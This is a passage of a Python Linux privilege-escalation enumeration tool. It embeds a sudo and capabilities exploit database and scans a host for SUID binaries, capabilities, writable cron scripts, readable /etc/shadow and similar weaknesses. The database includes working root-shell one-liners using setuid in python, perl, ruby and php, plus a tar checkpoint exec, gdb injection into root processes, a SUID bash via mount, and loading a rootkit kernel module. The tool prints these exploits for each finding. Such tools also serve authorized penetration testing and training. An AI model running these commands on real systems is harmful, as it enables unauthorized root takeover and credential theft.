      "pattern": "\\(ALL.*!root\\)",
      "description": "Can run as all users except root",
      "severity": "high",
      "exploit": "CVE-2019-14287 bypass with -u#-1"
    },
    {
      "pattern": "NOPASSWD.*\\/bin\\/.*sh",
      "description": "Passwordless sudo to shell",
      "severity": "critical",
      "exploit": "Direct shell access"
    },
    {
      "pattern": "pwfeedback",
      "description": "Password feedback enabled",
      "severity": "medium",
      "exploit": "CVE-2019-18634 buffer overflow"
    }
  ]
}
"""

CAPABILITIES_DB = r"""{
  "_meta": {
    "description": "Linux capabilities to privilege escalation mapping",
    "last_updated": "2025-11-05",
    "reference": "https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities"
  },
  "capabilities": {
    "CAP_CHOWN": {
      "severity": "high",
      "description": "Make arbitrary changes to file UIDs and GIDs",
      "exploit": "chown root:root /path/to/file && chmod +s /path/to/file",
      "impact": "Can change ownership of sensitive files",
      "example": "Modify /etc/passwd or SUID binaries"
    },
    "CAP_DAC_OVERRIDE": {
      "severity": "critical",
      "description": "Bypass file read, write, and execute permission checks",
      "exploit": "Read/write any file including /etc/shadow",
      "impact": "Complete filesystem access bypass",
      "example": "Read /etc/shadow, modify /etc/passwd"
    },
    "CAP_DAC_READ_SEARCH": {
      "severity": "high",
      "description": "Bypass file read permission checks and directory read/execute checks",
      "exploit": "Read any file on the system",
      "impact": "Can read sensitive files like /etc/shadow",
      "example": "cat /etc/shadow"
    },
    "CAP_FOWNER": {
      "severity": "high",
      "description": "Bypass permission checks on operations that require file UID match",
      "exploit": "Modify file permissions/ownership without being owner",
      "impact": "Can modify permissions on any file",
      "example": "chmod 777 /etc/shadow"
    },
    "CAP_FSETID": {
      "severity": "medium",
      "description": "Don't clear setuid/setgid bits when file is modified",
      "exploit": "Create SUID files",
      "impact": "Can create persistent SUID backdoors",
      "example": "Preserve SUID bit when modifying binary"
    },
    "CAP_KILL": {
      "severity": "medium",
      "description": "Bypass permission checks for sending signals",
      "exploit": "Send signals to any process",
      "impact": "Can kill privileged processes",
      "example": "kill -9 1 (kill init)"
    },
    "CAP_SETGID": {
      "severity": "critical",
      "description": "Make arbitrary manipulations of process GIDs",
      "exploit": "setgid(0) to gain root group",
      "impact": "Can change to any group including root",
      "example": "Change effective GID to 0"
    },
    "CAP_SETUID": {
      "severity": "critical",
      "description": "Make arbitrary manipulations of process UIDs",
      "exploit": "setuid(0) to gain root",
      "impact": "Direct root privilege escalation",
      "example": "python -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"
    },
    "CAP_SETPCAP": {
      "severity": "high",
      "description": "Add or remove capabilities",
      "exploit": "Grant yourself additional capabilities",
      "impact": "Can grant any capability to processes",
      "example": "Use libcap to add CAP_SETUID"
    },
    "CAP_LINUX_IMMUTABLE": {
      "severity": "medium",
      "description": "Set immutable and append-only flags",
      "exploit": "Remove immutable bit from files",
      "impact": "Modify protected system files",
      "example": "chattr -i /important/file"
    },
    "CAP_NET_BIND_SERVICE": {
      "severity": "low",
      "description": "Bind socket to privileged ports (<1024)",
      "exploit": "Bind to port 80/443",
      "impact": "Service impersonation",
      "example": "nc -l -p 80"
    },
    "CAP_NET_RAW": {
      "severity": "medium",
      "description": "Use RAW and PACKET sockets",
      "exploit": "Packet sniffing, spoofing",
      "impact": "Network traffic interception",
      "example": "tcpdump on any interface"
    },
    "CAP_SYS_ADMIN": {
      "severity": "critical",
      "description": "Wide range of system administration operations",
      "exploit": "Mount filesystems, namespace manipulation",
      "impact": "Near-complete root-equivalent power",
      "example": "mount -o bind / /mnt/escape"
    },
    "CAP_SYS_PTRACE": {
      "severity": "high",
      "description": "Trace arbitrary processes using ptrace",
      "exploit": "Inject code into root processes",
      "impact": "Code injection into privileged processes",
      "example": "gdb -p $(pidof root_process)"
    },
    "CAP_SYS_MODULE": {
      "severity": "critical",
      "description": "Load and unload kernel modules",
      "exploit": "Load malicious kernel module",
      "impact": "Complete kernel-level access",
      "example": "insmod /tmp/rootkit.ko"
    },
    "CAP_SYS_RAWIO": {
      "severity": "high",
      "description": "Perform I/O port operations and access /dev/mem",
      "exploit": "Direct memory access",
      "impact": "Read/write kernel memory",
      "example": "Access physical memory via /dev/mem"
    },
    "CAP_SYS_CHROOT": {
      "severity": "high",
      "description": "Use chroot() and change root directory",
      "exploit": "Chroot escape techniques",
      "impact": "Container/chroot breakout",
      "example": "Double chroot escape"
    },
    "CAP_SYS_BOOT": {
      "severity": "medium",
      "description": "Use reboot() and kexec_load()",
      "exploit": "System reboot or kernel replacement",
      "impact": "Denial of service or kernel takeover",
      "example": "reboot -f"
    },
    "CAP_SYS_NICE": {
      "severity": "low",
      "description": "Raise process nice value and change priority",
      "exploit": "DoS via resource manipulation",
      "impact": "Resource starvation attacks",
      "example": "nice -n -20 ./cpu_hog"
    },
    "CAP_SYS_RESOURCE": {
      "severity": "medium",
      "description": "Override resource limits",
      "exploit": "Bypass ulimit restrictions",
      "impact": "Exhaust system resources",
      "example": "setrlimit() to remove limits"
    },
    "CAP_SYS_TIME": {
      "severity": "medium",
      "description": "Set system clock",
      "exploit": "Time manipulation attacks",
      "impact": "Break time-based security",
      "example": "date -s"
    },
    "CAP_MKNOD": {
      "severity": "medium",
      "description": "Create special files using mknod()",
      "exploit": "Create device files",
      "impact": "Create /dev/* devices for access",
      "example": "mknod /tmp/sda1 b 8 1"
    },
    "CAP_AUDIT_WRITE": {
      "severity": "low",
      "description": "Write records to kernel auditing log",
      "exploit": "Audit log manipulation",
      "impact": "Cover tracks in audit logs",
      "example": "Write fake audit records"
    }
  },
  "exploitation_templates": {
    "CAP_SETUID_python": {
      "capability": "CAP_SETUID",
      "command": "python",
      "exploit": "python -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"
    },
    "CAP_SETUID_python3": {
      "capability": "CAP_SETUID",
      "command": "python3",
      "exploit": "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"
    },
    "CAP_SETUID_perl": {
      "capability": "CAP_SETUID",
      "command": "perl",
      "exploit": "perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/bash\";'"
    },
    "CAP_SETUID_ruby": {
      "capability": "CAP_SETUID",
      "command": "ruby",
      "exploit": "ruby -e 'Process::Sys.setuid(0); exec \"/bin/bash\"'"
    },
    "CAP_SETUID_php": {
      "capability": "CAP_SETUID",
      "command": "php",
      "exploit": "php -r 'posix_setuid(0); system(\"/bin/bash\");'"
    },
    "CAP_DAC_READ_SEARCH_tar": {
      "capability": "CAP_DAC_READ_SEARCH",
      "command": "tar",
      "exploit": "tar -cf /dev/null /etc/shadow --checkpoint=1 --checkpoint-action=exec=/bin/sh"
    },
    "CAP_SYS_PTRACE_gdb": {
      "capability": "CAP_SYS_PTRACE",
      "command": "gdb",
      "exploit": "gdb -p $(pidof root_process) -batch -ex 'call system(\"id > /tmp/output\")' -ex detach -ex quit"
    },
    "CAP_SYS_ADMIN_mount": {
      "capability": "CAP_SYS_ADMIN",
      "command": "mount",
      "exploit": "mount -o bind /bin/bash /tmp/bash && chmod +s /tmp/bash"
    }
  },
  "capability_combinations": [
    {
      "caps": ["CAP_SETUID", "CAP_SETGID"],
      "severity": "critical",
      "description": "Complete UID/GID manipulation",
      "impact": "Direct root escalation"
    },
    {
      "caps": ["CAP_DAC_OVERRIDE", "CAP_CHOWN"],
      "severity": "critical",
      "description": "Complete filesystem control",
      "impact": "Modify any file, change ownership"
    },
    {
      "caps": ["CAP_SYS_ADMIN", "CAP_SYS_PTRACE"],
      "severity": "critical",
      "description": "System-level control + process injection",
      "impact": "Multiple escalation paths"
    }
  ]
}
"""

# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================

def run_cmd(cmd, shell=True, timeout=5):
    """Execute command and return output, handle errors gracefully"""
    try:
        result = subprocess.run(
            cmd if not shell else cmd,
            shell=shell,
            capture_output=True,
            text=True,
            timeout=timeout
        )
        return result.stdout.strip()
    except (subprocess.TimeoutExpired, FileNotFoundError, PermissionError):
        return ""
    except Exception:
        return ""

def read_file(filepath):
    """Read file contents, return empty string on error"""
    try:
        with open(filepath, 'r') as f:
            return f.read()
    except:
        return ""

def file_exists(filepath):
    """Check if file exists"""
    return os.path.exists(filepath)

def is_writable(filepath):
    """Check if file/directory is writable"""
    return os.access(filepath, os.W_OK)

def get_file_perms(filepath):
    """Get file permissions as octal string"""
    try:
        return oct(os.stat(filepath).st_mode)[-4:]
    except:
        return ""

def find_files(pattern, paths=["/"], max_depth=None):
    """Find files matching pattern (glob-style)"""
    results = []
    cmd = f"find {' '.join(paths)} -name '{pattern}' 2>/dev/null"
    if max_depth:
        cmd = f"find {' '.join(paths)} -maxdepth {max_depth} -name '{pattern}' 2>/dev/null"
    output = run_cmd(cmd)
    if output:
        results = output.split('\n')
    return [r for r in results if r]

def extract_kernel_version(uname_output):
    """Extract kernel version from uname output"""
    match = re.search(r'(\d+)\.(\d+)\.(\d+)', uname_output)
    if match:
        return tuple(map(int, match.groups()))
    return (0, 0, 0)

def version_in_range(version, min_ver, max_ver):
    """Check if version is in range"""
    def parse_version(v):
        match = re.search(r'(\d+)\.(\d+)\.?(\d+)?', str(v))
        if match:
            return tuple(int(x) if x else 0 for x in match.groups())
        return (0, 0, 0)

    ver = parse_version(version)
    min_v = parse_version(min_ver)
    max_v = parse_version(max_ver)

    return min_v <= ver <= max_v

def compare_versions(ver1, ver2):
    """Compare two version strings. Returns -1 if ver1 < ver2, 0 if equal, 1 if ver1 > ver2"""
    def parse_version(v):
        # Extract numeric parts, handling suffixes like 'p2' or 'rc1'
        match = re.search(r'(\d+)\.(\d+)\.?(\d+)?([a-z])?(\d+)?', str(v))
        if match:
            major = int(match.group(1))
            minor = int(match.group(2))
            patch = int(match.group(3)) if match.group(3) else 0
            suffix = match.group(4) if match.group(4) else ''
            suffix_num = int(match.group(5)) if match.group(5) else 0
            return (major, minor, patch, suffix, suffix_num)
        return (0, 0, 0, '', 0)

    v1 = parse_version(ver1)
    v2 = parse_version(ver2)

    if v1 < v2:
        return -1
    elif v1 > v2:
        return 1
    else:
        return 0

# ============================================================================
# COLOR OUTPUT (Terminal formatting)
# ============================================================================

class Colors:
    """ANSI color codes for terminal output"""
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

def print_header(text):
    """Print section header"""
    print(f"\n{Colors.BOLD}{Colors.CYAN}{'='*70}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{text.center(70)}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.CYAN}{'='*70}{Colors.END}\n")

def print_finding(priority, title, details, exploit=""):
    """Print a finding with priority color coding"""
    colors = {
        "CRITICAL": Colors.RED,
        "HIGH": Colors.YELLOW,
        "MEDIUM": Colors.BLUE,
        "LOW": Colors.CYAN
    }
    color = colors.get(priority, Colors.END)

    print(f"{color}{Colors.BOLD}[{priority}] {title}{Colors.END}")
    if details:
        print(f"  {details}")
    if exploit:
        print(f"  {Colors.GREEN}[EXPLOIT]: {exploit}{Colors.END}")
    print()

# ============================================================================
# ENUMERATION FUNCTIONS
# ============================================================================

class SystemEnumerator:
    """System information enumeration"""

    def __init__(self):
        self.results = {}

    def enumerate_system_info(self):
        """Gather system information"""
        print_header("SYSTEM INFORMATION")

        # Kernel and OS
        uname = run_cmd("uname -a")
        proc_version = read_file("/proc/version")
        os_release = read_file("/etc/os-release")
        hostname = run_cmd("hostname")

        self.results['kernel'] = uname
        self.results['proc_version'] = proc_version
        self.results['os_release'] = os_release
        self.results['hostname'] = hostname

        print(f"{Colors.BOLD}Kernel:{Colors.END} {uname}")
        print(f"{Colors.BOLD}Hostname:{Colors.END} {hostname}")

        # Extract distribution info
        if os_release:
            for line in os_release.split('\n'):
                if line.startswith('PRETTY_NAME'):
                    print(f"{Colors.BOLD}OS:{Colors.END} {line.split('=')[1].strip('\"')}")

        # Security features
        self.check_security_features()

        return self.results

    def check_security_features(self):
        """Check for security protections"""
        # SELinux
        sestatus = run_cmd("sestatus")
        if sestatus and "enabled" in sestatus.lower():
            print(f"{Colors.GREEN}[✓] SELinux is enabled{Colors.END}")

        # AppArmor
        aa_status = run_cmd("aa-status 2>/dev/null")
        if aa_status:
            print(f"{Colors.GREEN}[✓] AppArmor is active{Colors.END}")

        # ASLR
        aslr = read_file("/proc/sys/kernel/randomize_va_space")
        if aslr == "2":
            print(f"{Colors.GREEN}[✓] ASLR is fully enabled{Colors.END}")
        elif aslr == "0":
            print_finding("HIGH", "ASLR is disabled",
                         "Address Space Layout Randomization is disabled")


class UserEnumerator:
    """User and privilege enumeration"""

    def __init__(self):
        self.results = {}

    def enumerate_users(self):
        """Gather user and group information"""
        print_header("USER & GROUP INFORMATION")

        # Current user
        current_user = run_cmd("whoami")
        user_id = run_cmd("id")
        groups = run_cmd("groups")

        self.results['current_user'] = current_user
        self.results['id'] = user_id
        self.results['groups'] = groups

        print(f"{Colors.BOLD}Current User:{Colors.END} {current_user}")
        print(f"{Colors.BOLD}ID Info:{Colors.END} {user_id}")
        print(f"{Colors.BOLD}Groups:{Colors.END} {groups}")

        # Check for interesting groups
        interesting_groups = ['docker', 'lxd', 'adm', 'disk', 'video', 'sudo', 'wheel']
        for group in interesting_groups:
            if group in groups:
                print_finding("HIGH", f"User is member of '{group}' group",
                            f"The {group} group may provide privilege escalation opportunities")

        # All users
        passwd = read_file("/etc/passwd")
        if passwd:
            users = [line.split(':')[0] for line in passwd.split('\n') if line and not line.startswith('#')]
            self.results['all_users'] = users
            print(f"\n{Colors.BOLD}Total users on system:{Colors.END} {len(users)}")

        # Superusers (UID 0)
        superusers = run_cmd("awk -F: '$3 == 0 {print $1}' /etc/passwd")
        if superusers:
            self.results['superusers'] = superusers.split('\n')
            print(f"{Colors.BOLD}Superuser accounts (UID 0):{Colors.END} {superusers}")

        return self.results

    def check_sudo_permissions(self):
        """Check sudo permissions"""
        print_header("SUDO PERMISSIONS")

        # Try sudo -l without password
        sudo_l = run_cmd("sudo -n -l 2>/dev/null")
        if sudo_l and "may not run sudo" not in sudo_l:
            self.results['sudo_permissions'] = sudo_l
            print_finding("CRITICAL", "Passwordless sudo permissions found!",
                        sudo_l)

        # Check sudo version
        sudo_version = run_cmd("sudo -V 2>/dev/null | grep 'Sudo version'")
        if sudo_version:
            self.results['sudo_version'] = sudo_version
            print(f"{Colors.BOLD}Sudo version:{Colors.END} {sudo_version}")

            # TODO: Match against SUDO_EXPLOITS_DB

        # Check sudoers file
        sudoers = read_file("/etc/sudoers")
        if sudoers:
            self.results['sudoers'] = sudoers
            # Check for dangerous configurations
            if "NOPASSWD" in sudoers:
                print_finding("HIGH", "NOPASSWD entries found in sudoers",
                            "Some commands can be run via sudo without password")

        return self.results

    def check_password_files(self):
        """Check password file accessibility"""
        print_header("PASSWORD FILES")

        # /etc/passwd
        passwd = read_file("/etc/passwd")
        if passwd:
            print(f"{Colors.GREEN}[✓] Can read /etc/passwd{Colors.END}")
            self.results['passwd'] = passwd

            # Check for hashes in passwd (old style)
            for line in passwd.split('\n'):
                if line and not line.startswith('#'):
                    parts = line.split(':')
                    if len(parts) > 1 and parts[1] not in ['x', '*', '!']:
                        print_finding("CRITICAL", "Password hash found in /etc/passwd!",
                                    f"User: {parts[0]}")

        # /etc/shadow
        shadow = read_file("/etc/shadow")
        if shadow:
            print_finding("CRITICAL", "Can read /etc/shadow!",
                        "Shadow file contains password hashes",
                        "Extract and crack hashes with john/hashcat")
            self.results['shadow'] = shadow

        # /etc/master.passwd (BSD)
        master_passwd = read_file("/etc/master.passwd")
        if master_passwd:
            print_finding("CRITICAL", "Can read /etc/master.passwd!",
                        "BSD shadow file accessible")
            self.results['master_passwd'] = master_passwd

        return self.results


class FileEnumerator:
    """File system and permission enumeration"""

    def __init__(self):
        self.results = {}
        self.gtfobins_db = json.loads(GTFOBINS_DB) if GTFOBINS_DB != "{DATABASE_WILL_BE_EMBEDDED_HERE}" else {}

    def find_suid_files(self):
        """Find SUID binaries"""
        print_header("SUID/SGID FILES")

        print(f"{Colors.CYAN}[*] Searching for SUID files... (this may take a moment){Colors.END}")
        suid_files = run_cmd("find / -perm -4000 -type f 2>/dev/null", timeout=60)

        if suid_files:
            suid_list = suid_files.split('\n')
            self.results['suid_files'] = suid_list
            print(f"{Colors.BOLD}Found {len(suid_list)} SUID files{Colors.END}\n")

            # Check against GTFOBins
            for suid_file in suid_list:
                binary_name = os.path.basename(suid_file)
                if binary_name in self.gtfobins_db:
                    exploit_info = self.gtfobins_db[binary_name]
                    if 'suid' in exploit_info:
                        print_finding("CRITICAL",
                                    f"Exploitable SUID binary: {suid_file}",
                                    f"Binary '{binary_name}' can be exploited for privilege escalation",
                                    '\n'.join(exploit_info['suid']) if isinstance(exploit_info['suid'], list) else exploit_info['suid'])

        # SGID files
        print(f"\n{Colors.CYAN}[*] Searching for SGID files...{Colors.END}")
        sgid_files = run_cmd("find / -perm -2000 -type f 2>/dev/null", timeout=60)

        if sgid_files:
            sgid_list = sgid_files.split('\n')
            self.results['sgid_files'] = sgid_list
            print(f"{Colors.BOLD}Found {len(sgid_list)} SGID files{Colors.END}\n")

            # Check against GTFOBins
            for sgid_file in sgid_list:
                binary_name = os.path.basename(sgid_file)
                if binary_name in self.gtfobins_db:
                    print_finding("HIGH",
                                f"Potentially exploitable SGID binary: {sgid_file}",
                                f"Binary '{binary_name}' may provide escalation opportunities")

        return self.results

    def find_capabilities(self):
        """Find files with capabilities"""
        print_header("FILE CAPABILITIES")

        print(f"{Colors.CYAN}[*] Searching for files with capabilities...{Colors.END}")
        getcap_output = run_cmd("getcap -r / 2>/dev/null", timeout=60)

        if getcap_output:
            self.results['capabilities'] = getcap_output
            print(f"{Colors.BOLD}Files with capabilities:{Colors.END}\n{getcap_output}\n")

            # TODO: Match against CAPABILITIES_DB for exploitable caps
            dangerous_caps = ['cap_setuid', 'cap_setgid', 'cap_dac_override', 'cap_sys_admin', 'cap_sys_ptrace']

            for line in getcap_output.split('\n'):
                for cap in dangerous_caps:
                    if cap in line.lower():
                        print_finding("CRITICAL",
                                    f"Dangerous capability found: {cap}",
                                    line,
                                    f"This capability can lead to privilege escalation")

        return self.results

    def find_writable_files(self):
        """Find world-writable files in interesting locations"""
        print_header("WRITABLE FILES")

        # Check specific important files
        important_files = [
            "/etc/passwd",
            "/etc/shadow",
            "/etc/sudoers",
            "/etc/hosts",
            "/etc/crontab"
        ]

        for filepath in important_files:
            if file_exists(filepath) and is_writable(filepath):
                print_finding("CRITICAL",
                            f"Writable system file: {filepath}",
                            "This file should not be writable by current user!")

        # Check for world-writable files in /etc
        writable_etc = run_cmd("find /etc -writable -type f 2>/dev/null", timeout=30)
        if writable_etc:
            files = writable_etc.split('\n')
            if files:
                print_finding("HIGH",
                            f"Found {len(files)} writable files in /etc",
                            f"Files: {', '.join(files[:10])}" + ("..." if len(files) > 10 else ""))

        return self.results

    def check_nfs_and_mounts(self):
        """Check NFS exports and filesystem mounts"""
        print_header("NFS & FILESYSTEM ANALYSIS")

        # /etc/exports
        exports = read_file("/etc/exports")
        if exports:
            print(f"{Colors.BOLD}/etc/exports:{Colors.END}\n{exports}\n")
            self.results['nfs_exports'] = exports

            # Check for no_root_squash
            if "no_root_squash" in exports:
                print_finding("CRITICAL", "NFS export with no_root_squash found!",
                            "Can mount as root and create SUID binaries",
                            "Mount the share, create SUID shell")

        # /etc/fstab analysis
        fstab = read_file("/etc/fstab")
        if fstab:
            self.results['fstab'] = fstab
            print(f"{Colors.BOLD}/etc/fstab:{Colors.END}\n{fstab[:500]}\n")

            # Check for credentials in fstab
            if any(keyword in fstab.lower() for keyword in ['username=', 'password=', 'credentials=']):
                print_finding("CRITICAL", "Credentials found in /etc/fstab!",
                            "fstab contains authentication credentials")

        # Current mounts
        mounts = run_cmd("mount")
        if mounts:
            # Check for interesting mount options
            for line in mounts.split('\n'):
                if 'rw' in line and 'nosuid' not in line and any(path in line for path in ['/tmp', '/dev/shm', '/var/tmp']):
                    print_finding("MEDIUM", "Writable mount without nosuid",
                                line,
                                "Can place SUID binaries here")

        return self.results


class LegacyAuthEnumerator:
    """Check for legacy authentication mechanisms"""

    def __init__(self):
        self.results = {}

    def check_legacy_auth(self):
        """Check .rhosts, hosts.equiv, and other legacy auth"""
        print_header("LEGACY AUTHENTICATION")

        # hosts.equiv
        hosts_equiv = read_file("/etc/hosts.equiv")
        if hosts_equiv:
            print_finding("HIGH", "/etc/hosts.equiv file found",
                        hosts_equiv,
                        "Legacy rsh/rlogin trust relationships")
            self.results['hosts_equiv'] = hosts_equiv

        # .rhosts files
        print(f"{Colors.CYAN}[*] Searching for .rhosts files...{Colors.END}")
        rhosts = run_cmd("find /home /root -name '.rhosts' 2>/dev/null", timeout=20)
        if rhosts:
            print_finding("HIGH", ".rhosts files found",
                        rhosts,
                        "Legacy authentication - may allow password-less login")
            self.results['rhosts'] = rhosts

        # .plan files
        plan_files = run_cmd("find /home -name '.plan' 2>/dev/null", timeout=20)
        if plan_files:
            print(f"{Colors.CYAN}[*] Found .plan files:{Colors.END}\n{plan_files}")

        return self.results


class LogAndMailEnumerator:
    """Enumerate log files and mail"""

    def __init__(self):
        self.results = {}

    def check_logs_and_mail(self):
        """Check accessible log and mail files"""
        print_header("LOG FILES & MAIL")

        # Check /var/log access
        print(f"{Colors.CYAN}[*] Checking log file access...{Colors.END}")
        log_access = run_cmd("ls -la /var/log/ 2>/dev/null | head -20")
        if log_access:
            print(f"{Colors.BOLD}/var/log/ contents:{Colors.END}\n{log_access}\n")

            # Check for readable logs
            readable_logs = run_cmd("find /var/log -type f -readable 2>/dev/null | head -20", timeout=20)
            if readable_logs:
                log_list = readable_logs.split('\n')
                if len(log_list) > 5:
                    print_finding("MEDIUM", f"Can read {len(log_list)} log files",
                                "May contain sensitive information")

        # Auth logs
        auth_logs = ["/var/log/auth.log", "/var/log/secure", "/var/log/messages"]
        for log in auth_logs:
            if file_exists(log):
                content = run_cmd(f"head -5 {log} 2>/dev/null")
                if content:
                    print_finding("MEDIUM", f"Can read {log}",
                                "Authentication log accessible")

        # Mail files
        print(f"\n{Colors.CYAN}[*] Checking mail files...{Colors.END}")
        mail_dir = run_cmd("ls -la /var/mail/ 2>/dev/null || ls -la /var/spool/mail/ 2>/dev/null")
        if mail_dir:
            print(f"{Colors.BOLD}Mail directory:{Colors.END}\n{mail_dir}\n")

            # Root's mail
            root_mail_paths = ["/var/mail/root", "/var/spool/mail/root"]
            for mail_path in root_mail_paths:
                if file_exists(mail_path):
                    mail_content = run_cmd(f"head -10 {mail_path} 2>/dev/null")
                    if mail_content:
                        print_finding("HIGH", "Can read root's mail!",
                                    mail_path,
                                    "May contain passwords or sensitive info")

        return self.results


class AdditionalSoftwareEnumerator:
    """Check for additional interesting software"""

    def __init__(self):
        self.results = {}

    def check_additional_software(self):
        """Check for Splunk, Jenkins, and other software"""
        print_header("ADDITIONAL SOFTWARE")

        software_checks = {
            'Splunk': {
                'paths': ['/opt/splunk', '/opt/splunkforwarder'],
                'binary': 'splunk'
            },
            'Jenkins': {
                'paths': ['/var/lib/jenkins', '/home/jenkins'],
                'binary': 'jenkins'
            },
            'Ansible': {
                'paths': ['/etc/ansible'],
                'binary': 'ansible'
            },
            'Puppet': {
                'paths': ['/etc/puppet', '/etc/puppetlabs'],
                'binary': 'puppet'
            },
            'Chef': {
                'paths': ['/etc/chef'],
                'binary': 'chef-client'
            },
            'Vault': {
                'paths': ['/etc/vault'],
                'binary': 'vault'
            },
            'Logstash': {
                'paths': ['/etc/logstash'],
                'binary': 'logstash'
            }
        }

        for software, config in software_checks.items():
            # Check if binary exists
            binary_path = run_cmd(f"which {config['binary']} 2>/dev/null")
            if binary_path:
                print(f"{Colors.BOLD}{software} found:{Colors.END} {binary_path}")
                self.results[software.lower()] = binary_path

            # Check for config directories
            for path in config['paths']:
                if file_exists(path):
                    print(f"{Colors.CYAN}[*] {software} config directory: {path}{Colors.END}")

                    # Check if readable
                    files = run_cmd(f"ls -la {path} 2>/dev/null | head -10")
                    if files and len(files) > 50:
                        print_finding("MEDIUM", f"{software} configuration accessible",
                                    path,
                                    "May contain credentials or sensitive data")

        # Check for Log4j
        print(f"\n{Colors.CYAN}[*] Checking for Log4j...{Colors.END}")
        log4j = run_cmd("find / -name 'log4j*.jar' 2>/dev/null | head -10", timeout=30)
        if log4j:
            print_finding("HIGH", "Log4j JAR files found",
                        log4j,
                        "Check versions for CVE-2021-44228 (Log4Shell)")

        return self.results


class TempAndCacheEnumerator:
    """Check temporary directories and cache files"""

    def __init__(self):
        self.results = {}

    def check_temp_and_cache(self):
        """Check /tmp, /dev/shm, and cache directories"""
        print_header("TEMPORARY FILES & CACHE")

        temp_dirs = ['/tmp', '/var/tmp', '/dev/shm']

        for temp_dir in temp_dirs:
            if file_exists(temp_dir):
                print(f"\n{Colors.BOLD}{temp_dir}:{Colors.END}")

                # Check permissions
                perms = run_cmd(f"ls -ld {temp_dir}")
                if perms:
                    print(perms)

                # List contents
                contents = run_cmd(f"ls -la {temp_dir} 2>/dev/null | head -20")
                if contents and len(contents) > 100:
                    # Count files
                    file_count = len(contents.split('\n'))
                    print(f"{Colors.CYAN}[*] Contains {file_count} items{Colors.END}")

                    # Check for interesting files
                    interesting = run_cmd(f"find {temp_dir} -type f -name '*.sh' -o -name '*.py' -o -name '*.pl' 2>/dev/null | head -10")
                    if interesting:
                        print_finding("LOW", f"Scripts found in {temp_dir}",
                                    interesting)

        # Coredumps
        print(f"\n{Colors.CYAN}[*] Checking for coredumps...{Colors.END}")
        cores = run_cmd("find /var /tmp -name 'core' -o -name 'core.*' 2>/dev/null | head -10", timeout=20)
        if cores:
            print_finding("MEDIUM", "Coredump files found",
                        cores,
                        "May contain sensitive data from crashed processes")

        # PHP sessions
        php_sessions = run_cmd("find /var/lib/php* -name 'sess_*' 2>/dev/null | head -10", timeout=15)
        if php_sessions:
            print_finding("MEDIUM", "PHP session files accessible",
                        "Session files may contain user data")

        return self.results


class NetworkEnumerator:
    """Network configuration enumeration"""

    def __init__(self):
        self.results = {}

    def enumerate_network(self):
        """Gather network information"""
        print_header("NETWORK INFORMATION")

        # IP addresses
        ip_addrs = run_cmd("ip addr show 2>/dev/null || ifconfig -a 2>/dev/null")
        if ip_addrs:
            self.results['ip_addresses'] = ip_addrs
            print(f"{Colors.BOLD}Network Interfaces:{Colors.END}\n{ip_addrs}\n")

        # Listening ports
        listening = run_cmd("ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null")
        if listening:
            self.results['listening_ports'] = listening
            print(f"{Colors.BOLD}Listening Ports:{Colors.END}\n{listening}\n")

        # Routing table
        routes = run_cmd("ip route 2>/dev/null || route -n 2>/dev/null")
        if routes:
            self.results['routes'] = routes
            print(f"{Colors.BOLD}Routing Table:{Colors.END}\n{routes}\n")

        return self.results


class ProcessEnumerator:
    """Process and service enumeration"""

    def __init__(self):
        self.results = {}

    def enumerate_processes(self):
        """Gather running process information"""
        print_header("RUNNING PROCESSES")

        # Process list
        processes = run_cmd("ps aux")
        if processes:
            self.results['processes'] = processes

            # Count processes by user
            root_procs = len([line for line in processes.split('\n') if line.startswith('root')])
            print(f"{Colors.BOLD}Processes running as root:{Colors.END} {root_procs}\n")

        # Check for interesting processes
        interesting_procs = ['mysql', 'postgres', 'apache', 'nginx', 'docker']
        for proc in interesting_procs:
            if proc in processes.lower():
                print(f"{Colors.CYAN}[*] Found {proc} process{Colors.END}")

        return self.results

    def enumerate_cron_jobs(self):
        """Check for cron jobs"""
        print_header("CRON JOBS & SCHEDULED TASKS")

        # System crontabs
        crontab = read_file("/etc/crontab")
        if crontab:
            self.results['crontab'] = crontab
            print(f"{Colors.BOLD}/etc/crontab:{Colors.END}\n{crontab}\n")

        # Cron directories
        cron_dirs = ["/etc/cron.d", "/etc/cron.daily", "/etc/cron.hourly", "/etc/cron.weekly", "/etc/cron.monthly"]
        for cron_dir in cron_dirs:
            if file_exists(cron_dir):
                files = run_cmd(f"ls -la {cron_dir}")
                if files:
                    print(f"{Colors.BOLD}{cron_dir}:{Colors.END}\n{files}\n")

                    # Check for writable cron scripts
                    writable = run_cmd(f"find {cron_dir} -writable -type f 2>/dev/null")
                    if writable:
                        print_finding("CRITICAL",
                                    f"Writable cron scripts in {cron_dir}",
                                    writable,
                                    "Modify cron script to execute commands as root")

        # Systemd timers
        timers = run_cmd("systemctl list-timers --all 2>/dev/null")
        if timers:
            self.results['systemd_timers'] = timers
            print(f"{Colors.BOLD}Systemd Timers:{Colors.END}\n{timers}\n")

        return self.results


class ContainerEnumerator:
    """Container and virtualization detection"""

    def __init__(self):
        self.results = {}

    def detect_containers(self):
        """Check if running in container or can exploit container tech"""
        print_header("CONTAINER & VIRTUALIZATION")

        # Docker checks
        self.check_docker()

        # LXC/LXD checks
        self.check_lxc()

        # Kubernetes checks
        self.check_kubernetes()

        return self.results

    def check_docker(self):
        """Docker-specific checks"""
        # Check if inside Docker container
        if file_exists("/.dockerenv"):
            print_finding("HIGH", "Running inside Docker container",
                        "/.dockerenv file exists",
                        "Check for container escape vectors")
            self.results['in_docker'] = True

        # Check cgroup for docker
        cgroup = read_file("/proc/1/cgroup")
        if "docker" in cgroup:
            print_finding("HIGH", "Docker container detected via cgroup",
                        "Process cgroup shows docker")
            self.results['in_docker'] = True

        # Check if docker is installed
        docker_version = run_cmd("docker --version 2>/dev/null")
        if docker_version:
            print(f"{Colors.BOLD}Docker installed:{Colors.END} {docker_version}")
            self.results['docker_version'] = docker_version

            # Check docker containers
            docker_ps = run_cmd("docker ps -a 2>/dev/null")
